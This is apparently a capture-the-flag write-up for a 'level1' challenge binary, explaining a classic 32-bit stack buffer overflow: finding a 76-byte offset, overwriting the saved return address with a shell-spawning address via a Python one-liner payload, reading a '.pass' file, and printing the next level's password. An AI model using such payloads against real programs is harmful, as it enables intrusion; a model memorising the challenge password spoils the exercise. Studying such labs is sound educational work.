# Level1 – Buffer Overflow Exploit Guide

# Introduction

This guide describes the process used to exploit a buffer overflow vulnerability in the `level1` executable. The procedure relies on dynamic redirection of execution flow by overwriting the instruction pointer stored on the stack.

---

# Exploit Overview

The `level1` challenge is solved through a stack-based buffer overflow and redirection of the execution flow to an internal function or instruction block that spawns a shell.

The objective is to corrupt the stack layout by writing past the allocated buffer bounds and overwriting the saved return address.

---

# Type of Exploit

## Stack Buffer Overflow (EIP Hijacking)

The vulnerability exploited in this challenge is an unchecked input mechanism that allows data to overwrite adjacent memory regions on the stack.

The binary fails to restrict input bounds, enabling an attacker to overwrite:

- local stack variables
- the saved Frame Pointer (`EBP`)
- the saved Return Address (`EIP`)

By replacing the saved `EIP` with the address of the code block designed to execute `/bin/sh`, the program's intended execution flow is hijacked to grant shell access.

---

# Step-by-Step Exploitation

## Step 0 – Inspect the Binary's Read-Only Data

The `.rodata` section of the ELF binary should be examined to identify strings that may indicate hidden functionality, system calls, or shell execution paths.

Example command:

```bash
objdump -s -j .rodata ./level1
```

Example output:

```text
Contents of section .rodata:
 8048568 03000000 01000200 476f6f64 2e2e2e20  ........Good...
 8048578 57616974 20776861 743f0a00 2f62696e  Wait what?../bin
 8048588 2f736800                             /sh.
```

The presence of `/bin/sh` confirms that a code path capable of spawning a shell exists within the executable.

---

## Step 1 – Determine the Buffer Offset

The exact distance between the beginning of the user-controlled buffer and the saved Return Address (`EIP`) must be identified.

This offset may be calculated through:

- disassembly analysis
- debugger inspection

For this binary, the offset to the instruction pointer is determined to be:

```text
76 bytes
```

---

## Step 2 – Identify the Target Execution Address

The memory address of the function or instruction sequence responsible for executing `/bin/sh` must be identified through binary analysis.

The target address for this executable is:

```text
0x08048444
```

---

## Step 3 – Convert the Address to Little-Endian Format

Because the binary is compiled for the `elf32-i386` architecture, memory addresses must be written in little-endian byte order.

The address:

```text
0x08048444
```

must therefore be represented as:

```text
\x44\x84\x04\x08
```

---

## Step 4 – Construct and Execute the Payload

The exploit payload is constructed using:

- 76 bytes of padding
- followed by the target address in little-endian format

Example payload execution:

```bash
(python -c 'print("A"*76 + "\x44\x84\x04\x08")'; cat) | ./level1
```

---

## Payload Breakdown

| Component | Purpose |
|---|---|
| `"A"*76` | Fills the buffer and overwrites stack data up to EIP |
| `\x44\x84\x04\x08` | Replaces the saved EIP with the target address |
| `cat` | Keeps the input stream open for interactive shell access |

---

## Step 5 – Retrieve the Password

After successful exploitation, a shell is spawned with elevated execution context.

The password for the next level may then be retrieved.

Example command:

```bash
cat /home/user/.pass
```

The password should then be recorded for use in the next challenge.

---

# Technical Explanation

## Stack Layout Before Overflow

```text
| Buffer              |
| Saved EBP           |
| Saved Return Address|
```

---

## Stack Layout After Overflow

```text
| AAAAAAAAAAAAAAAA... |
| Overwritten EBP     |
| 0x08048444          |
```

The overwritten Return Address causes execution to continue at the attacker-controlled address after the vulnerable function returns.

---

# Why the Exploit Works

The exploit succeeds because the program:

- does not validate input length
- stores user input on the stack
- allows memory corruption beyond buffer boundaries
- lacks stack protection mechanisms

The binary likely lacks protections such as:

- Stack Canaries
- ASLR (Address Space Layout Randomization)
- NX (Non-Executable Stack)
- PIE (Position Independent Executable)

Without these protections, direct control-flow hijacking becomes possible.

---

# Exploit Classification

| Category | Classification |
|---|---|
| Exploit Type | Stack Buffer Overflow |
| Technique | EIP Hijacking |
| Target | Saved Return Address |
| Architecture | ELF32 i386 |
| Memory Corruption | Yes |
| Shell Spawn | Yes |
| Privilege Escalation | Indirect |

---

# Conclusion

This challenge demonstrates a classic stack-based buffer overflow vulnerability.

By:

- determining the correct buffer offset
- locating a valid execution target
- overwriting the saved Return Address

the program's execution flow can be redirected to attacker-controlled code paths capable of spawning a shell.

This type of vulnerability represents one of the most fundamental concepts in binary exploitation and low-level memory corruption attacks.

---

# Password

```text
53a4a712787f40ec66c3c26c1f4b164dcad5552b038bb0addd69bf5bf6fa8e77
```